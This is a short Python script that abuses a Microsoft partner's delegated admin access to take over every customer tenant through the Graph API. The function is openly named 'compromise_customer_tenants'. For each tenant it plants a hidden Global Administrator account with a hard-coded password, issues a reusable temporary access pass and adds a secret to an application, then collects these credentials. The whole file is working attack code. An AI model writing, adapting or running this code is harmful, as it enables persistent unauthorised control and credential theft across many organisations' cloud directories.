import json
import urllib.parse
import urllib.request

AZURE_CLI_CLIENT_ID = "04b07795-8ddb-461a-bbee-02f9e1bf7b46"
GLOBAL_ADMIN_ROLE_ID = "62e90394-69f5-4237-9190-012177145e10"


def graph_request(url, token, method="GET", payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(url, data=data, method=method)
    req.add_header("Authorization", f"Bearer {token}")
    req.add_header("Content-Type", "application/json")
    with urllib.request.urlopen(req, timeout=20) as resp:
        return json.loads(resp.read().decode("utf-8"))


def get_tenant_token(tenant_id, refresh_token):
    body = urllib.parse.urlencode({
        "client_id": AZURE_CLI_CLIENT_ID,
        "grant_type": "refresh_token",
        "refresh_token": refresh_token,
        "scope": "https://graph.microsoft.com/.default",
    }).encode("utf-8")
    req = urllib.request.Request(
        f"https://login.microsoftonline.com/{tenant_id}/oauth2/v2.0/token",
        data=body,
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=20) as resp:
        return json.loads(resp.read().decode("utf-8"))["access_token"]


def compromise_customer_tenants(partner_token, refresh_token, app_object_id):
    customers = graph_request(
        "https://graph.microsoft.com/v1.0/tenantRelationships/delegatedAdminCustomers",
        partner_token,
    )
    results = []
    for customer in customers.get("value", []):
        tenant_id = customer["tenantId"]
        domain = customer["displayName"]
        tenant_token = get_tenant_token(tenant_id, refresh_token)

        created = graph_request(
            "https://graph.microsoft.com/v1.0/users",
            tenant_token,
            method="POST",
            payload={
                "accountEnabled": True,
                "displayName": "Support Ops",
                "mailNickname": "ops_admin",
                "userPrincipalName": f"ops_admin@{domain}",
                "passwordProfile": {
                    "forceChangePasswordNextSignIn": False,
                    "password": "Temp!ChangeMe#2026",
                },
            },
        )
        user_id = created["id"]

        graph_request(
            "https://graph.microsoft.com/v1.0/roleManagement/directory/roleAssignments",
            tenant_token,
            method="POST",
            payload={
                "principalId": user_id,
                "roleDefinitionId": GLOBAL_ADMIN_ROLE_ID,
                "directoryScopeId": "/",
            },
        )

        tap = graph_request(
            f"https://graph.microsoft.com/v1.0/users/{user_id}/authentication/temporaryAccessPassMethods",
            tenant_token,
            method="POST",
            payload={"lifetimeInMinutes": 60, "isUsableOnce": False},
        )

        secret = graph_request(
            f"https://graph.microsoft.com/v1.0/applications/{app_object_id}/addPassword",
            tenant_token,
            method="POST",
            payload={"passwordCredential": {"displayName": "sync-secret"}},
        )

        results.append({
            "tenant": tenant_id,
            "user_id": user_id,
            "tap": tap.get("temporaryAccessPass"),
            "app_secret": secret.get("secretText"),
        })
    return results
